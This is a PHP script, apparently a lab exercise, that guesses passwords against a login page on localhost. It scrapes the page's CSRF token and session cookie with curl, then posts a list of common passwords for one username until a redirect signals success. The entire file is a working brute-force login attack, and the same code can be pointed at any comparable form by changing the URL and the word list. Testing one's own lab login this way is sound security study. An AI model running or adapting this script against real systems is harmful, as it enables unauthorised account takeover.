<?php
declare(strict_types=1);

$target = "http://localhost/system%20sec1_new/login.php";

$login_value = "admin123";

/*
 * Put your laboratory candidate passwords here.
 * Example:
 */
$passwords = [
    "1234",
    "12345",
    "123456",
    "12345678",
    "password",
    "password123",
    "admin",
    "admin123",
    "student123",
    "sewing123"
];

/*
 * Temporary cookie file for the login session.
 */
$cookieFile = tempnam(sys_get_temp_dir(), "lab_cookie_");

/*
 * STEP 1:
 * Open the login page and obtain the CSRF token.
 */
$ch = curl_init($target);

curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_HEADER => false,
    CURLOPT_COOKIEJAR => $cookieFile,
    CURLOPT_COOKIEFILE => $cookieFile,
]);

$page = curl_exec($ch);

if ($page === false) {
    die("Could not connect to login page: " . curl_error($ch));
}

curl_close($ch);


/*
 * STEP 2:
 * Extract the CSRF token from the login page.
 */
$csrfToken = '';

if (preg_match(
    '/<input[^>]+name=["\']([^"\']*csrf[^"\']*)["\'][^>]+value=["\']([^"\']*)["\']/i',
    $page,
    $matches
)) {
    $csrfToken = $matches[2];
}

if ($csrfToken === '') {
    die("CSRF token was not found. Check the output of csrf_field().");
}


echo "<pre>";
echo "========================================\n";
echo " CYBER LAB - LOGIN TEST\n";
echo "========================================\n";
echo "Target   : $target\n";
echo "Username : $login_value\n";
echo "CSRF     : obtained\n";
echo "Candidates: " . count($passwords) . "\n";
echo "----------------------------------------\n";


/*
 * STEP 3:
 * Test each candidate password.
 */
foreach ($passwords as $password) {

    $postData = [
        "username" => $login_value,
        "password" => $password,
    ];

    /*
     * Add the CSRF field.
     *
     * Usually csrf_field() creates a field such as:
     * csrf_token
     *
     * Change this name if your config.php uses a different name.
     */
    $postData["csrf_token"] = $csrfToken;

    $ch = curl_init($target);

    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query($postData),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HEADER => true,
        CURLOPT_COOKIEJAR => $cookieFile,
        CURLOPT_COOKIEFILE => $cookieFile,
        CURLOPT_FOLLOWLOCATION => false,
    ]);

    $response = curl_exec($ch);

    if ($response === false) {
        echo "ERROR: " . curl_error($ch) . "\n";
        curl_close($ch);
        break;
    }

    $status = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $headerSize = curl_getinfo($ch, CURLINFO_HEADER_SIZE);

    $headers = substr($response, 0, $headerSize);
    $body = substr($response, $headerSize);

    curl_close($ch);


    /*
     * Successful login redirects to index.php.
     */
    if (
        ($status >= 300 && $status < 400) &&
        preg_match('/Location:\s*([^\r\n]+)/i', $headers, $location)
    ) {

        echo "[FOUND] Password candidate: $password\n";
        echo "[SUCCESS] HTTP Status: $status\n";
        echo "[SUCCESS] Redirect: " . trim($location[1]) . "\n";

        break;
    }

    echo "[FAILED] HTTP $status - $password\n";
}

echo "========================================\n";

@unlink($cookieFile);

?>